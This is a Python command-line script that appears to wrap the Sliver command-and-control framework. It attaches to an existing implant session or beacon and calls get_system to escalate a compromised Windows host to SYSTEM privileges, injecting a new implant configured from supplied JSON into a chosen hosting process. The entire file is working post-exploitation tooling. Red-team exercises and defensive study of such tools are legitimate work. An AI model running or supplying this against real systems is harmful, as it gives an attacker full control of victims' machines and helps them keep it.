#!/usr/bin/env python3
"""Attempt to escalate to SYSTEM (Windows only)."""

import argparse, asyncio, json, os, sys
_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, _ROOT)
sys.path.insert(0, os.path.join(_ROOT, "venv", "lib", "python3.13", "site-packages"))
from google.protobuf.json_format import MessageToDict, ParseDict
from tools._client import get_client, interact_session, interact_beacon

def _pb(pb):
    return {} if pb is None else MessageToDict(pb, preserving_proto_field_name=True, always_print_fields_with_no_presence=True)

def build_parser():
    p = argparse.ArgumentParser(description="Attempt to escalate to SYSTEM (Windows only). Returns UNIMPLEMENTED on Linux/macOS.")
    p.add_argument("--config", default=None, help="Path to Sliver operator config file")
    p.add_argument("--implant-id", required=True, help="Session or beacon ID")
    p.add_argument("--implant-type", default="session", choices=["session", "beacon"])
    p.add_argument("--hosting-process", required=True, help="Process to use for privilege escalation")
    cfg = p.add_mutually_exclusive_group(required=True)
    cfg.add_argument("--config-json", help="ImplantConfig JSON string for the new implant")
    cfg.add_argument("--config-file", help="Path to JSON file with ImplantConfig")
    return p

async def run(args):
    from sliver.protobuf import client_pb2
    if args.config_json:
        cfg = json.loads(args.config_json)
    else:
        with open(args.config_file) as f:
            cfg = json.load(f)
    config = ParseDict(cfg, client_pb2.ImplantConfig())
    client = await get_client(args.config) if args.config else await get_client()
    if args.implant_type == "session":
        interactive = await interact_session(client, args.implant_id)
    else:
        interactive = await interact_beacon(client, args.implant_id)
    result = await interactive.get_system(hosting_process=args.hosting_process, config=config)
    import asyncio as _asyncio
    if isinstance(result, _asyncio.Future):
        print(json.dumps({"status": "task_queued", "note": "Beacon task queued."}))
        return
    print(json.dumps(_pb(result), indent=2))

def main():
    args = build_parser().parse_args()
    try:
        asyncio.run(run(args))
    except KeyboardInterrupt:
        pass
    except Exception as e:
        print(json.dumps({"error": type(e).__name__, "message": str(e)}), file=sys.stderr)
        sys.exit(1)

if __name__ == "__main__":
    main()
